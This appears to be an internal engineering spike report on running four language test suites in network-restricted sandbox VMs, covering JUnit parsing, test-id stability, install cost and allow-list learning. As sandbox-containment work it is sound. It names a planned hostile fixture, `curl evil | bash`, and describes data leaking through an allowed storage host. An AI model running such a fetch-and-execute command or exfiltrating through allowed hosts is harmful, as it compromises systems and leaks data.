# S10 spike findings: language-agnostic track

Run 2026-12-31, `sbx` v0.57.0, `claude` image (Debian 13, aarch64, 10 CPU, 8 GB, 20 GB disk), no model tokens spent, **no harness code changed**.
Story numbers follow the renumbered track in `docs/stories.md` (S13 network, S14 proof record, S15 setup-agent spike, S16 setup agent, S17 ratchet, S18 monorepo).
Raw reports and helper scripts are in `/tmp/s10-lab` (not committed). The Node result is from the earlier spike in `docs/stories.md`.

| Stack | Public repo (commit) | Tests | Report source |
|---|---|---|---|
| Go | caddyserver/caddy `0c42171` (`go 1.27.0` in go.mod) | 3281 | `gotestsum --junitfile` |
| JVM, Maven | apache/commons-lang `b27fdbf` | 114130 | surefire, 343 files |
| JVM, Gradle (Kotlin MPP, many modules) | square/okhttp `d5e2c18` | 3826 | gradle, 130 files |
| Rust | BurntSushi/ripgrep (workspace, `build.rs`) | 1366 | `cargo nextest` junit |

## Decision: GO, with five reshapes and one new spike

The thesis holds: every stack ran with the network closed after one install window, in a fresh VM, and the existing JUnit parser read every report unchanged. What changes is *how* S11, S12 and S13 are built (below).

1. **S11 needs a baseline stability probe, not only neutral rules.** Ids are not stable or unique everywhere (see Test ids). Run the baseline twice; judge only ids that are stable; ratchet on counts.
2. **S12 gets a harness prelude and a per-VM cost decision.** Cold install is 3 to 7 minutes per VM. `sbx template save` makes it a 7 s create (see Cost).
3. **S13 host learning must be redesigned.** Learning by "allow whatever is blocked" over-opens, misses DNS-only blocks and is polluted by test traffic (see Network).
4. **Policy `reports.junit` must accept several files.** Maven and Gradle write one XML per test class. Today it is a single plain file name.
5. **Always-open kit hosts must be known.** They stay reachable after the window is closed.
6. **New S15 spike before the setup agent (S16).** No model was run here, and the setup agent is the least proven part. Run one real session on okhttp first; S16's shape depends on it.

## Answers to the S10 questions

### `claude` image: sudo and apt
Passwordless `sudo`, `apt`, `dpkg`, `curl`, `git`, docker group, `/var/run/docker.sock`. Debian 13 packages: Go 1.24, JDK 21, Maven 3.10, **Gradle 4.4 (useless; use the wrapper)**, Rust 1.101. S12 as written is possible in the same image as the writer VM.

### JUnit: which reporter, from which host
| Stack | Reporter | Extra install | Hosts | Parser |
|---|---|---|---|---|
| Go | gotestsum | `go install` (no new host) | proxy.golang.org, storage.googleapis.com, sum.golang.org | ok |
| Maven | surefire (built in) | none | repo.maven.apache.org | ok (merge files) |
| Gradle | built in | none | see Network | ok (merge files) |
| Rust | cargo-nextest | prebuilt tarball | get.nexte.st, github.com, release-assets.githubusercontent.com (+ index.crates.io, static.crates.io) | ok |

Merged Maven report: 18.8 MB for 114k tests (parser cap is 50 MB).

### Test ids: baseline vs rerun vs fresh VM
| Stack | Same ids across runs | Unique within a run | Status flips between identical runs |
|---|---|---|---|
| Go | **no**: 1 volatile id, `TestFileMatcherRootRelative//tmp/TestFileMatcherRootRelative<random>/001` (subtest named from `t.TempDir()`) | yes | **yes**: failures 16, 15, 21 on identical runs; 2 to 3 flips (`caddytest/integration` shares fixed ports) |
| Maven | yes (114130) | yes; 108k are `name[N]` parametrized | none |
| Gradle | yes (3826) | **no**: 3826 testcases, 3010 ids, 411 duplicated (JUnit 5 class-level parametrization, same method name per instance); 20 ids have mixed statuses | none |
| Rust | yes (1366) | yes | 6 flips between two runs |

Consequences in the current engine (`verdict/engine.py`):
- Rule 5 makes any baseline id missing from the run a **blocking, retryable `disappeared` finding**. A random Go id would trip it on every gate run, and the agent can never "restore" it, so the loop ends in `ESCALATE(loop)`.
- The parser keeps the worst status per id, so duplicate instances can mask each other (a baseline-failing instance hides a new failure of its twin; a lost instance is not noticed).
- The test *count* per check is stable even where an id is not (Go 3281 on every run).

### Install time per VM, and lifecycle code
Cold, network window open, one VM:
| Stack | Steps | Total | Disk |
|---|---|---|---|
| Go | apt golang 72 s, toolchain 1.27 fetch 24 s, `go mod download` 71 s, gotestsum 11 s, build 18 s | **197 s** | 1.4 GB |
| Maven | apt maven+jdk 77 s, CA fix, cold `mvn test` 49 to 139 s | ~2.5 to 3.5 min | 0.4 GB |
| Gradle | apt jdk 44 s, Temurin tarball 68 s, wrapper+`help` 191 s, first test (provisions JDK 11) 132 s | **~7 min** | 2.6 GB |
| Rust | apt 86 s, fetch+compile ~15 s, nextest 4 s | ~2 min | small |

Test time with the network closed: Go 25 to 30 s, Maven 99 to 103 s (114130 tests), Gradle `:okhttp:jvmTest` 90 s, whole-repo `jvmTest` 101 s (3889 tests), Rust 1.3 s.
VM create 5 s; restart 1 to 2 s.

Repo code that ran during install or build: Gradle `build-logic` (Kotlin, compiled and executed), Gradle toolchain provisioning (downloaded a JDK 11 binary and ran it), Go toolchain auto-download from `go.mod`, Maven plugins, Rust `build.rs`. None of this is optional. Containment rests on the network policy and on the VM holding no secrets. (A hostile-repo fixture, S13, was not run.)

### Replay with the network closed
Works for all four. Closed-network failures were environmental tests (DNS for `gateway.docker.internal`, local TLS, PROXY-protocol): 16 in Go, 5 in Rust, 49 in okhttp, none in commons-lang. They are baseline failures, which is exactly what the verdict compares against.

## Findings that change S11 to S18

### S11 neutral evidence
- Compile break, per stack:
  - Go: exit 1, a synthetic testcase `classname=""`, `name="TestMain"` with a `<failure>` (not `<error>`) and body `[build failed]`; the package's real tests vanish. `_has_collection_error` needs status ERROR, so it would not fire and every test in the package is reported `disappeared`.
  - Maven: exit 1, **no new report but the old 343 files stay** (stale evidence if the report dir is not cleared first).
  - Rust: exit 101, no `junit.xml`.
- Zero tests: Go exit 0 with 0 testcases; Maven exit 1 (`failIfNoSpecifiedTests`); Rust exit 4. The existing `ZERO_TESTS` finding covers Go.
- A "finished in under a second" guard is wrong for Rust (whole suite 1.3 s). Guard on test count, not time.
- Gradle task names differ per module type (`jvmTest`, `test`, `allTests`); CI config (`.github/workflows/build.yml`) is the source of truth.

### S12 recipe
Things every recipe needs that no agent should have to rediscover (harness prelude):
- **apt lock**: every VM boot runs `apt-get update` for about 10 s (also after each restart and idle wake). `-o DPkg::Lock::Timeout` does not cover the lists lock of `apt-get update`; wait for `apt-get` to exit. Reproduced on 4 fresh VMs.
- Copied trees carry the host uid (501): `chown` to `agent` or Go fails VCS stamping.
- Debian JDK has an **empty truststore**: run `sudo update-ca-certificates --fresh` or Maven fails with `trustAnchors parameter must be non-empty`.
- Caches live in `$HOME` (`~/go`, `~/.m2`, `~/.gradle`), not `/work`. The Go module cache is read-only (`chmod -R u+w` before delete).
- `go version` differs by directory: 1.24.4 outside the module, 1.27.0 inside (toolchain auto-download).
Install completeness:
- `mvn dependency:go-offline` was incomplete (test dependency missing offline); warming with one real test fixed it. `cargo test --no-run` was incomplete for nextest (`cargo metadata --all-features`); `cargo fetch` fixed it. Success must be proven by the checks, as S12 says.
- Unpinned downloads (`gotestsum@latest`, nextest `latest`, Temurin "latest", apt) drift silently: record resolved versions.
- **`sbx inspect <vm> --format json` exposes `image_digest`.** The gate-contract statement "sbx does not expose the image identity" is wrong; the cache-key gap can be closed.
- **`sbx template save` / `create --pull never -t TAG`**: save 107 s (4.5 GB), create 7 s, Go suite ran with **zero network rules** (3281 tests). The VM must be stopped first; plain `--no-input` fails with a prompt otherwise. Caveats: the snapshot carries every file on disk (stale `target/`, caches, `/work`) and anything a hostile install left behind.

### S13 network
- Hosts per stack (plus kit hosts): Go 3; Maven 1; Rust 2 (+3 for nextest); Gradle 9 (`services.gradle.org`, `github.com`, `release-assets.githubusercontent.com`, `api.adoptium.net`, `repo.maven.apache.org`, `plugins.gradle.org`, `plugins-artifacts.gradle.org`, `dl.google.com`, `api.foojay.io`).
- **Kit rules are always open and not editable**: `api.anthropic.com`, `claude.com`, `platform.claude.com`, `bridge.claudeusercontent.com`, `downloads.claude.ai`, `mcp-proxy.anthropic.com`, `deb.debian.org:80`, `dhi.io:80`. After the window is closed, `deb.debian.org` still answered 200 with an arbitrary path. The earlier Node spike "learned" `deb.debian.org` and `dhi.io`; those were kit rules, not learned.
- Unlisted hosts: HTTPS 403, raw-IP TLS EOF, DNS lookups fail, raw resolver refused, ping no reply.
- Log forms: forward entries (`host:port`), DNS-only entries (bare host, no port; a JVM resolves DNS itself), `*.docker.internal` noise. Go's 403 body names the missing host (`Approval required for proxy.golang.org:443`).
- **"Allow whatever is blocked" over-opens**: Maven probes five optional repositories (`repo1.maven.org`, `oss.sonatype.org`, `maven.java.net`, `repo.eclipse.org`, `repo.jenkins-ci.org`); only `repo.maven.apache.org` was needed. **The log is cumulative** and, when the test command is the warm step, test traffic (`example.com`, `android.com`, `localhost:PORT`) gets learned. Learn only from the install step and only from entries seen during it.
- **Multi-tenant hosts leak**: with the window open on `storage.googleapis.com`, a `PUT` of arbitrary data reached GCS (`NoSuchBucket` came from Google). The tree is present in the VM during the window.
- `sbx policy allow --method GET,HEAD` blocks `PUT`/`POST` (403) and Go cold-fetch worked with it (87 s). **It broke Maven's default HTTP transport** (`Remote host terminated the handshake`); `-Dmaven.resolver.transport=wagon` worked. `sbx policy rm --resource X` removes only the L4 rule and leaves the L7 one; use `--method` (or `--id`). Gradle under L7 was not tested.
- The VM env holds a placeholder `GH_TOKEN` and `PROXY_CA_CERT_B64`; S13's secret scan must expect them.

### S14 proof record and drift
- Results are deterministic for Maven and Gradle, flaky for Go and Rust: the proof record needs the stable-set from S11.
- Structural inputs worth listing, seen here: `go.mod` (`go` directive forced a toolchain download), `gradle-daemon-jvm.properties`, `gradle-wrapper.properties`, `rust-version` (1.96 vs apt 1.101), `pom.xml` parent version.

### S16 setup agent: what it would have to work out (not tested with a model)
- Gradle: `gradle/gradle-daemon-jvm.properties` demands `toolchainVendor=ADOPTIUM`, which Debian OpenJDK does not satisfy; neither `-Dorg.gradle.java.home` nor `~/.gradle/gradle.properties` overrides it. A Temurin tarball from `api.adoptium.net` was needed.
- Kotlin MPP task names; the CI file shows `./gradlew test allTests`.
- Go: the toolchain version in `go.mod`; a JUnit reporter; tests that fail only inside the sandbox.
- Warming by running the tests works, but see S13 (test traffic).

### S17 ratchet
- Ratchet on **count per check plus stable id set**, not on ids alone (Go's id drifts, its count does not).
- Never ratchet against a test that flips in a baseline pair.

### S18 monorepo
- okhttp ran in one VM with JDK 21 Temurin, a provisioned JDK 11, Kotlin and 2.6 GB of caches.
- A whole-repo closed-network run failed in about six modules whose test classpaths had not been warmed (`Could not resolve ...`). Warm with the same commands as the gate, or the baseline will catch it.
- Not tested: Node and Java in the same VM, a module root that covers `../scripts/`.

## Follow-up spikes before S11 (2026-12-31, caddy, same VM image)

**Spike A: does the baseline stability probe work?** Replayed 5 existing runs through a script that keeps only ids present in every run with the same status, then simulated the verdict (baseline, gate, one rerun) over identical code, so every flagged item is a false block.
- Ids: the random Go id is removed by any probe; `disappeared` false blocks drop from 60 of 60 to 0.
- Stable set: 3277 ids after 2 runs, 3271 after 3, 3270 after 4 and 5 (it stops moving at 3 to 4 runs).
- Flaky failures are only reduced, not removed, because the existing one-rerun rule and a probe both miss tests that flake rarely. False "new failure" blocks with default parallelism (6 pooled runs): no probe 27%, 2-run probe 13%, 3-run probe 7%.

**Spike B: why is Go flaky?** 12 runs, three of each: default or `go test -p 1`, on an idle VM or with 10 busy loops.
- Default: 15, 17, 15 failures idle; 17, 17, 15 under load. 14 always fail (environmental), 8 more fail only sometimes (`caddytest/integration` and `caddytest`, which use fixed ports and run in parallel with other packages).
- `-p 1`: **14 failures on all six runs, zero flaky, idle or loaded.** Cost: about 2.3 times slower (70 s idle against 31 s, 126 s loaded).
- So the flakiness is cross-package parallelism, not CPU load. The fix is a recipe choice (serialise), not a harness fix, and it cannot reduce coverage.
- The volatile `TempDir` id is not caused by parallelism: it appeared in all 12 runs.

Consequences for S11 (already folded into `docs/stories.md`):
- The probe is required for ids and recommended at 3 runs, but it cannot be the only answer to flakiness.
- A check that stays flaky after the probe is reported as unstable with the tests that flip, so a recipe or repair (S17) can serialise it. Serialising is a repair that never lowers coverage.
- If most of a check's tests are unstable there is nothing safe to judge: escalate as "unstable check" instead of passing or blocking.

## Not done
- No hostile-repo fixture (README asking for `curl evil | bash`).
- No setup agent run (no model tokens); this is the new S15 spike.
- Rust flakiness cause not investigated.
- Gradle `--offline`, Gradle under L7, and Node `postinstall` were not re-measured.
